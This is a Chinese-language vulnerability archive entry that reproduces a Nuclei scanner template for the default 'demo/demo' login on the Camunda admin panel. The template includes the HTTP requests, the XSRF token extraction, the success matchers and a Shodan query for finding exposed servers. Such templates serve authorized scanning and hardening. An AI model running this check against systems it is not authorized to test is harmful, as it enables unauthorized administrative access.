---
title: 'camunda-default-login: Camunda - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Camunda
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/camunda/camunda-default-login.yaml
biupoc_url: https://poc.biu.life/ti/R5hWKY3FM69cpLWsA36LJkQ49n0ZFdCBvnDa_OnFxfYYSqYdOegDjrHoOF6-pA07xIP9JyyWmRlSQ3I
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/camunda/camunda-default-login.yaml
- https://medium.com/camunda-hub/camunda-7-how-to-change-the-default-username-and-password-of-super-user-in-camunda-02bd99162045
- https://forum.camunda.io/t/i-want-to-know-what-the-default-account-and-password-are/8705
- https://docs.onap.org/projects/onap-so/en/latest/developer_info/Camunda_Cockpit_Community_Edition.html
- https://unsupported.docs.camunda.io/1.3/docs/self-managed/operate-deployment/authentication/
- https://docs.camunda.io/docs/8.7/self-managed/operate-deployment/operate-authentication/
- https://s4e.io/tools/camunda-default-login-scanner
- https://docs.camunda.org/get-started/spring-boot/configuration/
---

# camunda-default-login: Camunda - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R5hWKY3FM69cpLWsA36LJkQ49n0ZFdCBvnDa_OnFxfYYSqYdOegDjrHoOF6-pA07xIP9JyyWmRlSQ3I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Camunda
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Camunda login panel contains a default login vulnerability.

## PoC

```yaml
id: camunda-default-login

info:
  name: Camunda - Default Login
  author: bhutch
  severity: high
  description: |
    Camunda login panel contains a default login vulnerability.
  reference:
    - https://github.com/camunda/camunda-docs-manual/blob/master/content/webapps/admin/user-management.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.html:"Camunda Welcome"
  tags: default-login,camunda,vuln

http:
  - raw:
      - |
        GET /camunda/app/welcome/default/ HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /camunda/api/admin/auth/user/default/login/welcome HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=UTF-8
        Accept: application/json, text/plain, */*
        X-Xsrf-Token: {{xsrf_token}}

        username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - demo
      password:
        - demo

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"userId"'
          - '"authorizedApps"'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: xsrf_token
        group: 1
        internal: true
        part: header
        regex:
          - '(?i)Set-Cookie: XSRF-TOKEN=([A-Za-z0-9_.-]+)'
# digest: 4b0a00483046022100901b6f5dff0eb5e1cc09c9dbf44f52c74685ed05bd7a4daa11b486e715b16f330221009682092dd6c810660674ab5b439e074e1f476e7fd71069a567d5a4db7d7f0e16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_camunda-default-login-camunda-default-login.yaml`](../../pocs/2025/2025_camunda-default-login-camunda-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/camunda/camunda-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/camunda/camunda-default-login.yaml
- https://medium.com/camunda-hub/camunda-7-how-to-change-the-default-username-and-password-of-super-user-in-camunda-02bd99162045
- https://forum.camunda.io/t/i-want-to-know-what-the-default-account-and-password-are/8705
- https://docs.onap.org/projects/onap-so/en/latest/developer_info/Camunda_Cockpit_Community_Edition.html
- https://unsupported.docs.camunda.io/1.3/docs/self-managed/operate-deployment/authentication/
- https://docs.camunda.io/docs/8.7/self-managed/operate-deployment/operate-authentication/
- https://s4e.io/tools/camunda-default-login-scanner
- https://docs.camunda.org/get-started/spring-boot/configuration/
